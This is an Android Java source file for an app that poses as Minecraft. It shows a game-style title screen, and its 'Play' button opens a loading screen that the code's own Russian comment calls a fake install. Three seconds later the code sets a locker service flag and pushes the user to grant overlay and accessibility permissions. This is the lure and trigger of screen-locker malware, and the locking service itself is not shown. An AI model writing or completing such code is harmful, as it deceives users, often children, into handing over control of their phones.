package com.example.locker;

import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import androidx.appcompat.app.AppCompatActivity;

public class MainActivity extends AppCompatActivity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527); // Зеленый цвет как в Minecraft
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            // Показываем фейковую установку
            layout.removeAllViews();
            TextView loading = new TextView(this);
            loading.setText("Загрузка мира...\nУстановка ресурсов...");
            loading.setTextSize(24);
            loading.setTextColor(0xFFFFFFFF);
            loading.setGravity(Gravity.CENTER);
            layout.addView(loading);

            // Ждем 3 секунды и включаем блокировку
            new Handler().postDelayed(() -> {
                LockerService.isLocked = true;
                
                if (!Settings.canDrawOverlays(MainActivity.this)) {
                    startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
                } else {
                    Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                    startActivity(intent);
                }
            }, 3000);
        });
    }
}
